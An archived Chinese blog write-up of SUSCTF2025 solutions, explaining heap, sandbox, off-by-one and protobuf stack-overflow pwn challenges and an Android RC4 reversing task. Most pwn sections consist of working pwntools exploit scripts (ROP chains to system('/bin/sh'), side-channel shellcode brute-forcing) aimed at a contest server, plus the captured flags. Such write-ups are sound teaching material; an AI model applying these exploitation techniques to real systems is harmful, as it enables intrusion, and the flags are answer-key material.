---
title: SUSCTF2025-wp
author: iyheart
blog_name: iyheart的博客
blog_url: https://iyheart.github.io/
source_url: https://iyheart.github.io/2025/10/08/CTFblog/write_up%E7%B3%BB%E5%88%97blog/2025%E5%B9%B4/SUSCTF2025-wp
published_at: '2025-10-08'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- 博客
- 笔记
summary: 前言：国际赛打不动越打越自闭，打打国内的顺便复建一下pwn。
license: 版权归原作者所有
content_hash: sha256:051e7c1f4a3fd4163729e21dd3b52a4491e9d4dfe521566e468311d11f4da9e9
---

> **原文标题**：SUSCTF2025-wp
> **作者 / 博客**：iyheart（[iyheart的博客](https://iyheart.github.io/)）
> **原文链接**：<https://iyheart.github.io/2025/10/08/CTFblog/write_up%E7%B3%BB%E5%88%97blog/2025%E5%B9%B4/SUSCTF2025-wp>
> **发布日期**：2025-10-08 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

密码爆零了QAQ，pwn的话利用点比较简单，但是挖洞和逆向的过程非常有趣，而且题目本身出的难度不大（除了内核题。）

# PWN

## babyHeap

### babyHeap-分析

- 做出来的时候就在想是不是非预期了，结合出题人给的提示，我应该是非预期手法做的。非预期手法其实根本不需要打`tcache_attack`。非预期的利用点在上海磐石中有考过，我也把这题作为stdout利用的例题之一了。[IO利用之stdout任意读 | iyheart的博客](https://iyheart.github.io/2025/07/20/CTFblog/PWN%E7%B3%BB%E5%88%97blog/Linux_pwn/4.IO_FILE/IO%E5%88%A9%E7%94%A8%E4%B9%8Bstdout%E4%BB%BB%E6%84%8F%E8%AF%BB/)
- 先查看保护机制，发现保护全开。

![image-20251006232303192](./images/01.webp)

- 看看`IDA pro`反编译的这个程序代码，经典的堆菜单题。

![image-20251006232332193](./images/02.webp)

- 漏洞点有两个，第一个在`delete`这边，存在一个`UAF`漏洞

![image-20251006232412584](./images/03.webp)

- 第二个在`edit`这边，存在数组越界

![image-20251006232511784](./images/04.webp)

- 这里我只使用数组越界，不用堆的打法。这里先是数组越界到`-8`这边，修改`stdout`结构体，可以泄露`libc`的地址。
- 然后再使用一次数组越界，继续修改`stdout`，此时泄露`environ`这个保存在libc中的变量，该变量存储的值其实就是栈地址。
- 这样`libc、栈`这两个地址都有了，然后需要确定调用`edit`时返回地址存放的栈地址。
- 接下来就是最关键的一个点，这个点其实在`8`月份的上海磐石就已经考过了。在索引`-11`的这个地方，有一个自己指向自己的`.data`段。这就给我们提供了一次任意地址写的机会。

![image-20251006233111523](./images/05.webp)

![image-20251006233124287](./images/06.webp)

- 此时可以先调用`edit()`将`0x564aef61d008 ◂— 0x564aef61d008`，修改成`0x564aef61d008 —▸ stack_addr`
- 之后再调用`edit`，此时这样就可以直接修改返回地址，还可以绕过`canary`。
- exp如下：

```python
from pwn import *
for i in range(100):
    #p = process('./babyHeap')
    p = remote('106.14.191.23',53057)
    libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
    context.log_level = 'debug'
    def add(content):
        p.sendlineafter(b'choice:',b'1')
        p.sendafter(b'user name:',content)

    def delete(idx):
        p.sendlineafter(b'choice:',b'2')
        p.sendlineafter(b'enter user id: ',str(idx).encode())

    def show(idx):
        p.sendlineafter(b'choice:',b'3')
        p.sendlineafter(b'enter user id: ',str(idx).encode())

    def edit(idx,content):
        p.sendlineafter(b'choice:',b'4')
        p.sendlineafter(b'enter user id: ',str(idx).encode())
        p.sendafter(b'[+] enter new user name: ',content)

    # 先使用UAF泄露出堆的地址以便后续利用,但是后面发现UAF没有-11索引好用就放弃了
    add(b'a'*8)
    delete(0)
    show(0)
    #gdb.attach(p)
    #pause()
    p.recvuntil(b'username: ')
    leak = p.recvline()[:-1]
    print('[+] leak:',leak)
    leak = u64(leak.ljust(8,b'\x00'))
    key = leak
    print('[+] key:',hex(key))
    print('[+] leak:',hex(leak))
    heap_one = leak*(2**12) + 0x2a0
    heap_base = heap_one - 0x12a0
    print('heap_one:',hex(heap_one))
    print('heap_base:',hex(heap_base))

    payload = p64(0xFBDA1800) + p64(0)*3 + p16(0x00)
    edit(-8,payload)
    sleep(0.1)
    libc_leak = p.recvuntil(b'\x7f')[-6:]
    print('libc_leak----->',libc_leak)
    libc_leak = u64(libc_leak.ljust(8,b'\x00'))
    print('libc_leak----->',hex(libc_leak))
    #gdb.attach(p)
    pause()

    if libc_leak & 0xfff == 0x150:
        p.recvuntil(b'create')
        print('libc_leak----->',hex(libc_leak))
        libc_base = libc_leak - 0xf150 - 0x21A000
    elif libc_leak & 0xfff == 0x87c:
        p.recvuntil(b'create')
        print('libc_leak----->',hex(libc_leak))
        libc_base = libc_leak - 0x87c - 0x1E2000
    elif libc_leak & 0xfff == 0xff0:
        p.recvuntil(b'create')
        print('libc_leak----->',hex(libc_leak))
        libc_base = libc_leak - 0x8BFF0
    elif libc_leak & 0xfff == 0x580:
        p.recvuntil(b'create')
        print('libc_leak----->',hex(libc_leak))
        libc_base = libc_leak - 0x21B580
    else:
        p.close()
        continue

    environ = libc_base + libc.sym['environ']
    print('[+] environ_addr:',hex(environ))
    payload = p64(0xFBDA1800) + p64(0)*3 + p64(environ) + p64(environ+8)
    edit(-8,payload)
    stack_addr = u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
    print('[+] stack_addr:',hex(stack_addr))
    ret_addr = stack_addr - 0x140

    #add(b'a')
    #add(b'a')
    #delete(1)
    #delete(2)
    #ret_addrr = stack_addr - 0xE9-0x8 - 0x50
    #add(b'a')
    #add(b'a')
    #delete(5)
    #delete(6)
    edit(-11,p64(ret_addr))
    system_addr = libc_base + libc.sym['system']
    binsh_addr = libc_base + next(libc.search(b'/bin/sh\x00'))
    #add(b'a')
    pop_rdi = libc_base + 0x2a3e5
    ret = libc_base + 0x29139
    payload = p64(ret)+p64(pop_rdi) + p64(binsh_addr)+ p64(system_addr)
    pause()
    edit(-11,payload)
    #gdb.attach(p)
    p.interactive()
```

![image-20251006233413081](./images/07.webp)

### babyHeap-flag

```python
susctf{th1s_1s_6a6y_h4@p_6842e397e2cb}
```

## jail

真服了这题，原来是静态flag，一直舍不得重置靶机，导致后面死循环进程原来越多，爆破起来非常不流畅。然后重置一回靶机再进行爆破发现非常流畅QAQ，要是在这题花少点时间，估计还可以把密码签到题牢出来的QAQ。

### jail-分析

- 查看一下保护机制，发现也是保护全开。

![image-20251006233916204](./images/08.webp)

- 再进行程序的逆向，发现是个沙箱题

![image-20251006234015543](./images/09.webp)

- 看看沙箱，沙箱出来啥也没有，但是发现是通过`prctl()`禁用的沙箱。没有仔细了解`prctl()`的参数，但是平时做沙箱题的时候，会发现使用`prctl()`开的沙箱的程序。该程序使用`seccomp-tools`查看禁用规则常常会和输出结果相反。
- 这题查看的规则是什么都没禁用，那就当他什么都被禁用了，没办法直接打印，那就侧信道爆破，而且`flag`已经被读到内存中了。

![image-20251006234049092](./images/10.webp)

- 调试的时候会发现存放`flag`的内存地址在栈上有出现，这样就非常好办了

![image-20251006234721027](./images/11.webp)

- 接下来就是爆破需要用到的`shellcode`

```python
payload = asm(f"""
        pop rdi
        pop rdi
        pop rdi
        pop rdi
        pop rbx
        mov al,0x66
    aaa:
        cmp al,byte ptr [rbx+1]
        nop
        nop
        nop
        nop
        nop
        nop
        nop
        je aaa
""")
```

- 爆破的完整代码如下：

```python
from pwn import *
import string
gdbscript=r"""
           b *$rebase(0x1447)
           set follow-fork-mode child
"""
flag = "susctf{71m3_w1ll_t3ll_"#"w1ll_t3ll_509cb0c1274d}"
#p = gdb.debug('./jail',gdbscript=gdbscript)
#i是爆破flag的索引
x = "_}"+string.digits + string.ascii_letters + "}"
print(x)
candidate = '0123456789abcdef_ABCDEFGHIJKLMNOPQRSTUVWXYZghijklmnopqrstuvwxyz{}'
for i in range(len(flag),0x80):
    # j是爆破flag的ascii码
    for j in x:
        print(f"在爆破第{i}个字符,尝试字符{j},此时flag为{flag}")
        #p = process('./jail')
        p = remote('106.14.191.23',59387)
        #context.log_level = 'debug'
        context.arch = 'amd64'
        #print(j.to_bytes(1,'big'))
        if i == 0:
            payload = b'____[\xb0'+j.encode()+b':\x03\x90\x90\x90\x90\x90\x90\x90t\xf5'
        else:
            payload = b'____[\xb0'+j.encode()+b':C' + i.to_bytes(1,'big') + b'\x90\x90\x90\x90\x90\x90\x90t\xf4'
        #b'____[\xb0 !   :C   \x02   t\xf9'
        p.sendafter(b'Input your code :',payload)
        p.recvuntil(b'jail :')
        try:
            p.recvuntil(b'aaasda',timeout=3.5)
            flag += j
            print('flag----->',flag)
            sleep(0.5)
            p.close()
            break
        except:
            p.close()
            continue
```

![image-20251006233818330](./images/12.webp)

### jail-flag

```python
susctf{71m3_w1ll_t3ll_fd9cb0c12d4d}
```

## monitor

这题也折磨了好久，太久没打pwn都在学密码，手生了，再加上自己做题本来就慢。

### monitor-分析

这题给了一个程序附件，还给了一个自己编写的动态链接库。

- 查看一下保护机制，发现`canary`没有开。

![image-20251006235812678](./images/13.webp)

- 然后直接分析程序，程序的大致逻辑就是：
  - 输入一个文件名，程序可以读取这个文件（有waf，会检查文件路径，是否存在`../`、`./`、`/`），并且将这个文件内容前`0x1000`字节读取到内存里面去，并且还会将文件的内容输出出来。
  - 还会检查将要输出的内容是否有子字符串`susctf`，如果存在该子字符串就会提示要不要继续输出。继续输出的话程序会崩溃，而不输出，该字符串仍然会被保留在内存中。
  - 还有就是输入`exit.run`会退出程序。

![image-20251006235733664](./images/14.webp)

- 这里的漏洞点其实在这个地方，当时还以为只能`off-by-null`，但其实是`off-by-one`

![image-20251007000429193](./images/15.webp)

- 但是要怎么泄露呢？在运行一次这个程序就会发现，当前文件路径下会多了一个`log.txt`，相当于文件`write`、`read`、`open`的日志。`log.txt`只会存放着`liblayer.so的地址`和`程序的基地址`，还会泄露`栈地址`。

![image-20251007000716776](./images/16.webp)

- 并且此时可以进行`off-by-one`利用这样就可以进行栈迁移，而栈地址又泄露出来，直接栈迁移到栈上，比较有操作性。并且在调试的时候还选用了如下的`gadget`，发现`call 0x5fe9`不会使得程序崩溃

```python
# 0x000000000000604c: mov edi, 1; call 0x5fe9; pop rbp; ret;
```

![image-20251007001303999](./images/17.webp)

![image-20251007001328823](./images/18.webp)

- exp如下：

```python
from pwn import *
p = process('./monitor')

#p = remote('106.14.191.23',57976)
context.log_level = 'debug'
payload = b'aaa'
pause()
p.sendlineafter(b'What file you want open?\n',payload)
p.sendlineafter(b'What file you want open?\n',b'log.txt')
p.recvuntil(b'this file.\n')
leak_libc = p.recvuntil(b', request')[-23:-9].decode()
leak_pie = p.recvuntil(b', request')[-23:-9].decode()
p.recvuntil(b', request')
p.recvuntil(b', request')
leak_stack = p.recvuntil(b', request')[-23:-9].decode()
leak_libc = int(leak_libc,16)
leak_stack = int(leak_stack,16)
leak_pie = int(leak_pie,16)
print('[+]leak_libc----->',hex(leak_libc))
print('[+]leak_pie------>',hex(leak_pie))
print('[+]leak_stack---->',hex(leak_stack))
libc_base = leak_libc - 0x71E8
pie_base = leak_pie - 0x20F0
content_stack = leak_stack - 0x2002
bss_addr = pie_base + 0x4000 + 0x500
# 0x0000000000005ae0 : mov rdx, qword ptr [rbp - 0x518] ; syscall
# 0x00000000000067b2 : mov edx, 0xc9ffffdf ; ret
# rax=1,rdi=1,rsi=content_stack,edx = 0xc9ffffdf
# 0x0000000000006209: mov qword ptr [rbp - 8], rdi; mov rax, qword ptr [rbp - 8]; pop rbp; ret; 等价于mov rax,rdi; pop rbp; ret;
# 0x000000000000620d: mov rax, qword ptr [rbp - 8]; pop rbp; ret;
# 0x000000000000604c: mov edi, 1; call 0x5fe9; pop rbp; ret;
# 0x0000000000005030: mov rsi, qword ptr [rbp - 0x130]; mov edx, dword ptr [rbp - 0x128]; syscall;
mov_rdx = libc_base + 0x67b2
mov_edi = libc_base + 0x604c
mov_rax_rdi = libc_base + 0x6209
mov_rsi = libc_base + 0x5030
print('[+]libc_base:',hex(libc_base))
print('[+]pie_base:',hex(pie_base))
print('[+]content_stack:',hex(content_stack))
p.sendline('flag')
p.sendline(b'n')
ret_stack = leak_stack + 0x86
gad_start = ret_stack - 0x80 + 0x8

print("[+]gad_start:",hex(gad_start))
payload = b'exit.run'+cyclic(0x6+0x8)+p64(mov_rdx)+p64(mov_edi)
payload+= p64(ret_stack-0x8)+p64(mov_rax_rdi)+p64(ret_stack-0x10+0x120)+p64(mov_rsi)
payload+=cyclic(0x87-0x9-0x58-0x6)+p64(content_stack)+p64(0x50)+p64(1)+p64(gad_start)+p8(0x7f)
gdb.attach(p)
pause()
#p.sendline(b'liblayer.so')
p.send(payload)
p.interactive()
```

![image-20251007001526159](./images/19.webp)

### monitor-flag

```python
susctf{1s_s4fe_t0_put_So_NNuch_Dat4_in_7he_l0g_0088e23e15df}
```

## simple_message

大二的时候安装了一下`protobuf`的环境，但是关于`protobuf`的pwn和逆向当时鸽了，没学。这个是比赛的时候现学的。难点在逆向。

### simple_message-分析

- 首先查看一下保护机制，没开`pie`，这题是静态编译的，所以`canary`这个检测是有错误的，实际上程序是有开启`canary`保护的。

![image-20251007001821715](./images/20.webp)

- 接下来就是逆向一下程序：

![image-20251007001921249](./images/21.webp)

![image-20251007001942423](./images/22.webp)

- 逆向过程不多说了，直接说漏洞点，漏洞点其实比较简单。在`show()`函数这边，其实是有一个泄露的，`buf`这边只有`264字节`，而输出其实可以输出`512`字节，这样就可以将`canary`、`stack_addr`给泄露出来了

![image-20251007002211941](./images/23.webp)

- 而`edit`这个函数里面是存在栈溢出漏洞的，难点主要在于逆向`protobuf`结构体。

![image-20251007002431744](./images/24.webp)

- 首先要确定`protobuf`结构体在程序中的位置，直接定位`message_unpack`这个函数的地址个参数，这个参数存放的就是`protobuf`的一个结构体

![image-20251007002529059](./images/25.webp)

- 在`descriptor`下方其实就是我们消息的结构体，直接开始逆向`message_name`、`message_id`、`message_lable`、`message_type`

![image-20251007002734985](./images/26.webp)

- 其中`command`还是个枚举类型，还需要逆向枚举类型

![image-20251007002900197](./images/27.webp)

- 之后还原出结构体，使用`protoc --python_out=. msg.proto`，将其编译成`.py`文件

```protobuf
syntax = "proto3"; # 不知道是proto2还是proto3,直接就先使用proto3了
message msg
{
    string username=1;
    string password=2;
    enum Command {
        CMD_UNKNOWN = 0;
        CMD_LOGIN = 1;
        CMD_ECHO = 2;
        CMD_PROCESS = 3;
        CMD_EXIT = 4;
        CMD_SHOW = 5;
        CMD_SPECIAL = 6;
    }
    Command command=3;
    bytes data=4;
    int32 size=5;
}
```

- 之后还发现有`system`和`/bin/sh`，剩下的就没难度了

![image-20251007003100244](./images/28.webp)

![Snipaste_2025-10-07_00-31-10](./images/29.webp)

- exp如下：

```python
from os import system
from pwn import *
import msg_pb2
#p = process('./simple_message_patched')
p = remote("106.14.191.23",52871)
context.log_level = 'debug'

def proto_echo(data,size):
    msg = msg_pb2.msg()
    msg.username = "admin"
    msg.password = "P@ssw0rd123"
    msg.command = 2
    msg.data = data
    msg.size = size
    return msg.SerializeToString()

def proto_edit(data,size):
    msg = msg_pb2.msg()
    msg.username = "admin"
    msg.password = "P@ssw0rd123"
    msg.command = 3
    msg.data = data
    msg.size = size
    return msg.SerializeToString()

def proto_show(data,size):
    msg = msg_pb2.msg()
    msg.username = "admin"
    msg.password = "P@ssw0rd123"
    msg.command = 5
    msg.data = data
    msg.size = size
    return msg.SerializeToString()

def proto_hook(data,size):
    msg = msg_pb2.msg()
    msg.username = "admin"
    msg.password = "P@ssw0rd123"
    msg.command = 6
    msg.data = data
    msg.size = size
    return msg.SerializeToString()

payload = proto_echo(b'aaa',100)
payload = proto_edit(b'bbbb',100)
payload = proto_show(b'aasdas',264+8+8)
p.sendline(str(len(payload)).encode())
#gdb.attach(p)
#pause()
p.sendafter(b'> Enter message length:',payload)
leak = p.recvuntil(b'> Enter message length:')[-7-0x20-0x10:-0x10-0xa]
leak_stack = leak[-6:]
canary = leak[-6-8:-6]
print('[+] leak:',leak)
print('[+] leak_stack',leak_stack.hex())
print('[+] canary:',canary.hex())
leak_stack = u64(leak_stack.ljust(8,b'\x00'))
canary = u64(canary)
print('[+] leak_stack',hex(leak_stack))
print('[+] canary',hex(canary))
pop_rdi = 0x402748
ret = 0x40101a
system_addr = 0x401FD0
sh_addr = 0x4C1125
payload = b'a'*0x108 + p64(canary) + p64(leak_stack)+p64(pop_rdi) + p64(sh_addr)+p64(system_addr)
payload = proto_edit(payload,310)
p.sendline(str(len(payload)).encode())
pause()
p.send(payload)
"""
0x0000000000402748 : pop rdi ; ret
0x000000000040101a : ret
"""
p.interactive()
```

- 这边也附上`msg_pb2.py`文件

```python
# -*- coding: utf-8 -*-
# Generated by the protocol buffer compiler.  DO NOT EDIT!
# NO CHECKED-IN PROTOBUF GENCODE
# source: msg.proto
# Protobuf Python Version: 5.29.1
"""Generated protocol buffer code."""
from google.protobuf import descriptor as _descriptor
from google.protobuf import descriptor_pool as _descriptor_pool
from google.protobuf import runtime_version as _runtime_version
from google.protobuf import symbol_database as _symbol_database
from google.protobuf.internal import builder as _builder
_runtime_version.ValidateProtobufRuntimeVersion(
    _runtime_version.Domain.PUBLIC,
    5,
    29,
    1,
    '',
    'msg.proto'
)
# @@protoc_insertion_point(imports)

_sym_db = _symbol_database.Default()

DESCRIPTOR = _descriptor_pool.Default().AddSerializedFile(b'\n\tmsg.proto\"\xdb\x01\n\x03msg\x12\x10\n\x08username\x18\x01 \x01(\t\x12\x10\n\x08password\x18\x02 \x01(\t\x12\x1d\n\x07\x63ommand\x18\x03 \x01(\x0e\x32\x0c.msg.Command\x12\x0c\n\x04\x64\x61ta\x18\x04 \x01(\x0c\x12\x0c\n\x04size\x18\x05 \x01(\x05\"u\n\x07\x43ommand\x12\x0f\n\x0b\x43MD_UNKNOWN\x10\x00\x12\r\n\tCMD_LOGIN\x10\x01\x12\x0c\n\x08\x43MD_ECHO\x10\x02\x12\x0f\n\x0b\x43MD_PROCESS\x10\x03\x12\x0c\n\x08\x43MD_EXIT\x10\x04\x12\x0c\n\x08\x43MD_SHOW\x10\x05\x12\x0f\n\x0b\x43MD_SPECIAL\x10\x06\x62\x06proto3')

_globals = globals()
_builder.BuildMessageAndEnumDescriptors(DESCRIPTOR, _globals)
_builder.BuildTopDescriptorsAndMessages(DESCRIPTOR, 'msg_pb2', _globals)
if not _descriptor._USE_C_DESCRIPTORS:
  DESCRIPTOR._loaded_options = None
  _globals['_MSG']._serialized_start=14
  _globals['_MSG']._serialized_end=233
  _globals['_MSG_COMMAND']._serialized_start=116
  _globals['_MSG_COMMAND']._serialized_end=233
# @@protoc_insertion_point(module_scope)
```

![image-20251007003401749](./images/30.webp)

### simple_message-flag

```python
flag{8bded2c3ed85}
```

# RE

## android-native

### android-native-分析

- 附件是一个`apk`文件，并且题目是`android-native`，应该主要考察的就是`native`层的逆向。还是按照步骤一步一步来，先将apk安装到雷电模拟器后再打开。发现就是这么一个简单的界面。

![image-20251006225103355](./images/31.webp)

- 然后再使用`jadx`进行`java`层的逆向，看看`java`层有没一些细节的东西。然而并没有，`flag`的判断逻辑全部都在`native`层。

![image-20251006225154434](./images/32.webp)

- 那就直接进行`native`层的逆向分析，将`apk`文件解压缩，翻到`lib`文件夹，发现竟然有`x86_64`的`so`文件，那就直接逆向`x86_64`的`so`文件。还是`x86_64`的汇编看得舒服。

![image-20251006225323935](./images/33.webp)

- 使用`IDA pro`反编译后发现加密逻辑主要就在这两个函数中。

![image-20251006225504844](./images/34.webp)

- 对于`sub_950`来说，是一个异或赋值操作。

![image-20251006225535932](./images/35.webp)

- 而在`sub_A60`这边会发现密文，并且密钥其实就是上面异或后的东西。并且根据特征与积累，再加上`AI`分析一下基本上就能判断出`sub_A60`就是一个`RC4`加密算法。

![image-20251006225752755](./images/36.webp)

- 先求出异或后的密钥：

```python
c = "1m1r6rqro1l~dr"
print(chr(ord(c[0])),end="")
print(chr(ord(c[1])^1),end="")
print(chr(ord(c[2])^1),end="")
print(chr(ord(c[3])^4),end="")
print(chr(ord(c[4])^5),end="")
print(chr(ord(c[5])^1),end="")
print(chr(ord(c[6])^4),end="")
print(chr(ord(c[7])^1),end="")
print(chr(ord(c[8])^9),end="")
print(chr(ord(c[9])^1),end="")
print(chr(ord(c[10])^9),end="")
print(chr(ord(c[11])^8),end="")
print(chr(ord(c[12])^1),end="")
print(chr(ord(c[13])),end="")
# 1l0v3susf0ever
```

- 然后直接在线`rc4`解密即可。

![image-20251006225929338](./images/37.webp)

![image-20251006225948930](./images/38.webp)

### android-native-flag

```python
susctf{de094624-8f5b-44dc-810c-58132a2b5ea3}
```
